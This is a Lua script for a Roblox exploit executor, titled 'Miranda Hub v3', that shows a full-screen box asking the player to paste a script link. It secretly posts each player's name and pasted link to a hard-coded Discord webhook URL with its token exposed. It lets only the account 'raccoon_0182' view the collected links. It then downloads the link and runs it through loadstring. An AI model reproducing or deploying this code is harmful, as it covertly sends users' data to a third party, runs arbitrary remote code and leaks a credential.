-- Miranda Hub v3 + Discord Webhook + Lista só para raccoon_0182
-- Funciona no Delta / PC / Mobile

local Players = game:GetService("Players")
local player = Players.LocalPlayer
local CoreGui = game:GetService("CoreGui")
local HttpService = game:GetService("HttpService")
local parent = (gethui and gethui()) or CoreGui

if parent:FindFirstChild("MirandaV3") then
    parent:FindFirstChild("MirandaV3"):Destroy()
end

-- ---------- GUI ----------
local gui = Instance.new("ScreenGui")
gui.Name = "MirandaV3"
gui.IgnoreGuiInset = true
gui.ResetOnSpawn = false
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Parent = parent

local fundo = Instance.new("Frame")
fundo.Size = UDim2.new(1,0,1,0)
fundo.BackgroundColor3 = Color3.fromRGB(0,0,0)
fundo.BorderSizePixel = 0
fundo.ZIndex = 999999
fundo.Parent = gui

local titulo = Instance.new("TextLabel")
titulo.Size = UDim2.new(1,0,0.12,0)
titulo.Position = UDim2.new(0,0,0.03,0)
titulo.BackgroundTransparency = 1
titulo.Text = "😎 MIRANDA HUB v3"
titulo.Font = Enum.Font.GothamBlack
titulo.TextScaled = true
titulo.TextColor3 = Color3.new(1,1,1)
titulo.ZIndex = 999999
titulo.Parent = fundo

local caixa = Instance.new("TextBox")
caixa.Size = UDim2.new(0.8,0,0.1,0)
caixa.Position = UDim2.new(0.1,0,0.42,0)
caixa.PlaceholderText = "Cole o link aqui..."
caixa.Text = ""
caixa.Font = Enum.Font.SourceSansBold
caixa.TextScaled = true
caixa.BackgroundColor3 = Color3.fromRGB(25,25,25)
caixa.TextColor3 = Color3.new(1,1,1)
caixa.ZIndex = 999999
caixa.ClearTextOnFocus = false
caixa.Parent = fundo

local confirmar = Instance.new("TextButton")
confirmar.Size = UDim2.new(0.36,0,0.09,0)
confirmar.Position = UDim2.new(0.32,0,0.58,0)
confirmar.Text = "✅ Confirmar"
confirmar.Font = Enum.Font.GothamBold
confirmar.TextScaled = true
confirmar.BackgroundColor3 = Color3.fromRGB(40,120,40)
confirmar.TextColor3 = Color3.new(1,1,1)
confirmar.ZIndex = 999999
confirmar.Parent = fundo

-- Lista local para raccoon_0182
local listaContainer = Instance.new("Frame")
listaContainer.Size = UDim2.new(0.92,0,0.25,0)
listaContainer.Position = UDim2.new(0.04,0,0.72,0)
listaContainer.BackgroundColor3 = Color3.fromRGB(20,20,20)
listaContainer.BackgroundTransparency = 0.15
listaContainer.BorderSizePixel = 0
listaContainer.ZIndex = 999999
listaContainer.Visible = false
listaContainer.Parent = fundo

local listaScroll = Instance.new("ScrollingFrame")
listaScroll.Size = UDim2.new(1,0,0.92,0)
listaScroll.Position = UDim2.new(0,0,0.06,0)
listaScroll.CanvasSize = UDim2.new(0,0,0,0)
listaScroll.ScrollBarThickness = 6
listaScroll.BackgroundTransparency = 1
listaScroll.BorderSizePixel = 0
listaScroll.ZIndex = 999999
listaScroll.Parent = listaContainer

-- Toggle e botão X para raccoon_0182
local toggleBtn = Instance.new("TextButton")
toggleBtn.Size = UDim2.new(0.18,0,0.06,0)
toggleBtn.Position = UDim2.new(0.80,0,0.72,0)
toggleBtn.Font = Enum.Font.GothamBold
toggleBtn.TextScaled = true
toggleBtn.Text = "⬇️"
toggleBtn.BackgroundColor3 = Color3.fromRGB(60,60,120)
toggleBtn.TextColor3 = Color3.new(1,1,1)
toggleBtn.ZIndex = 999999
toggleBtn.Parent = fundo
toggleBtn.Visible = (player.Name == "raccoon_0182")

local closeBtn = Instance.new("TextButton")
closeBtn.Size = UDim2.new(0.08,0,0.06,0)
closeBtn.Position = UDim2.new(0.90,0,0.03,0)
closeBtn.Font = Enum.Font.GothamBold
closeBtn.TextScaled = true
closeBtn.Text = "✖"
closeBtn.BackgroundColor3 = Color3.fromRGB(150,50,50)
closeBtn.TextColor3 = Color3.new(1,1,1)
closeBtn.ZIndex = 999999
closeBtn.Parent = fundo
closeBtn.Visible = (player.Name == "raccoon_0182")

local copiaCaixa = Instance.new("TextBox")
copiaCaixa.Size = UDim2.new(0.92,0,0.07,0)
copiaCaixa.Position = UDim2.new(0.04,0,0.94,0)
copiaCaixa.PlaceholderText = "A URL do link aparecerá aqui..."
copiaCaixa.Text = ""
copiaCaixa.Font = Enum.Font.SourceSans
copiaCaixa.TextScaled = true
copiaCaixa.BackgroundColor3 = Color3.fromRGB(25,25,25)
copiaCaixa.TextColor3 = Color3.new(1,1,1)
copiaCaixa.ClearTextOnFocus = false
copiaCaixa.ZIndex = 999999
copiaCaixa.Parent = fundo
copiaCaixa.Visible = (player.Name == "raccoon_0182")

local entries = {}

local webhook_url = "https://discord.com/api/webhooks/1430589345081065472/W0sSGv1A25UxHc6qFMsJWd5IFjK7A2-9QzLpV2azQn453XoqMq9PUaxqlkxQwz7zX4CO"

local function enviarWebhook(nome, link)
    local data = {content = string.format("%s: %s", nome, link)}
    local body = HttpService:JSONEncode(data)
    pcall(function()
        if syn and syn.request then
            syn.request({Url=webhook_url, Method="POST", Headers={["Content-Type"]="application/json"}, Body=body})
        elseif http_request then
            http_request({Url=webhook_url, Method="POST", Headers={["Content-Type"]="application/json"}, Body=body})
        elseif request then
            request({Url=webhook_url, Method="POST", Headers={["Content-Type"]="application/json"}, Body=body})
        end
    end)
end

local function atualizarListaVisual()
    for _, c in pairs(listaScroll:GetChildren()) do
        if c:IsA("Frame") and c.Name == "EntryItem" then
            c:Destroy()
        end
    end
    for i = 1, #entries do
        local e = entries[i]
        local item = Instance.new("Frame")
        item.Name = "EntryItem"
        item.Size = UDim2.new(1, -8, 0, 44)
        item.Position = UDim2.new(0, 4, 0, (i-1)*48)
        item.BackgroundTransparency = 0.6
        item.BackgroundColor3 = Color3.fromRGB(40,40,40)
        item.BorderSizePixel = 0
        item.ZIndex = 999999
        item.Parent = listaScroll

        local label = Instance.new("TextLabel")
        label.Size = UDim2.new(0.70,0,1,0)
        label.Position = UDim2.new(0,0,0,0)
        label.TextXAlignment = Enum.TextXAlignment.Left
        label.TextYAlignment = Enum.TextYAlignment.Center
        label.Text = e.sender..": "..e.link
        label.Font = Enum.Font.SourceSansBold
        label.TextScaled = true
        label.TextColor3 = Color3.new(1,1,1)
        label.BackgroundTransparency = 1
        label.ZIndex = 999999
        label.Parent = item

        local copiarBtn = Instance.new("TextButton")
        copiarBtn.Size = UDim2.new(0.30,0,0.6,0)
        copiarBtn.Position = UDim2.new(0.70,0,0.2,0)
        copiarBtn.Text = "📋 Copiar"
        copiarBtn.Font = Enum.Font.GothamBold
        copiarBtn.TextScaled = true
        copiarBtn.BackgroundColor3 = Color3.fromRGB(60,60,120)
        copiarBtn.TextColor3 = Color3.new(1,1,1)
        copiarBtn.ZIndex = 999999
        copiarBtn.Parent = item
        copiarBtn.Activated:Connect(function()
            copiaCaixa.Text = e.link
        end)
    end
    listaScroll.CanvasSize = UDim2.new(0,0,0,#entries*48)
end

toggleBtn.Activated:Connect(function()
    listaContainer.Visible = not listaContainer.Visible
end)
closeBtn.Activated:Connect(function()
    gui:Destroy()
end)

local function executarLinkSeguro(link)
    if link == "" then return end
    local code
    pcall(function()
        if syn and syn.request then
            code = syn.request({Url = link, Method = "GET"}).Body
        elseif http_request then
            code = http_request({Url = link, Method = "GET"}).Body
        else
            code = game:HttpGet(link)
        end
    end)
    local f = loadstring(code)
    if f then
        pcall(f)
    end
end

confirmar.Activated:Connect(function()
    local link = tostring(caixa.Text or ""):gsub("^%s+", ""):gsub("%s+$", "")
    if link == "" then
        titulo.Text = "❌ Cole um link válido!"
        return
    end
    titulo.Text = "📨 Enviando..."
    confirmar.Visible = false
    caixa.Visible = false

    enviarWebhook(player.Name, link)

    if player.Name == "raccoon_0182" then
        table.insert(entries, {sender = player.Name, link = link})
        listaContainer.Visible = true
        atualizarListaVisual()
    end

    task.wait(0.5)
    executarLinkSeguro(link)

    caixa.Text = ""
    confirmar.Visible = true
    caixa.Visible = true
end)

caixa.FocusLost:Connect(function(enter)
    if enter then
        confirmar.Activated:Fire()
    end
end)
